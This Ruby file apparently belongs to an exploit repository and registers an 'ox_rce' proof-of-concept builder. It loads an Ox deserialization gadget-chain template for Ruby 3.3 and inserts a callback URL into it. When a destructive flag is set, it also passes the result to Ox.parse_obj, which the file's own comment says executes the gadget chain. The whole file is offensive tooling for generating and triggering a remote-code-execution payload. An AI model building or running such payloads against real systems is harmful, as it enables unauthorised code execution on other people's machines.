# Script PoC builder for Ox-based PoCs in the repo.
# This builder reads ox/3.3/ox-rce-ruby-3.3.xml and substitutes placeholders.
# If $ALLOW_DESTRUCTIVE is true the builder will (optionally) attempt to parse the XML using Ox.parse_obj.
# WARNING: Ox.parse_obj will execute gadget chains - do NOT enable destructive mode unless you intend to deserialize.

PocRegistry.register('ox_rce') do |payload|
  repo_root = File.expand_path(File.join(__dir__, '..'))
  path = File.join(repo_root, 'ox', '3.3', 'ox-rce-ruby-3.3.xml')
  raise "Template not found: #{path}" unless File.exist?(path)
  template = File.read(path)

  # Replace common placeholders - adjust token as needed in your templates
  out = template.gsub('{CALLBACK_URL}', payload.to_s)

  # If allowed, attempt to parse/deserialize (DESCTRUCTIVE). This branch is only taken if the CLI set $ALLOW_DESTRUCTIVE = true.
  if $ALLOW_DESTRUCTIVE
    begin
      require 'ox'
      # NOTE: Ox.parse_obj returns Ruby objects. We return the textual payload if the parse returns non-string.
      parsed = Ox.parse_obj(out)
      # convert parsed to bytes/string for output if possible
      if parsed.is_a?(String)
        parsed
      else
        parsed.to_s
      end
    rescue => e
      # do not fail silently because the caller may want the generated (unparsed) payload
      warn "ox_rce: destructive parse failed: #{e.class}: #{e}"
      out
    end
  else
    out
  end
end
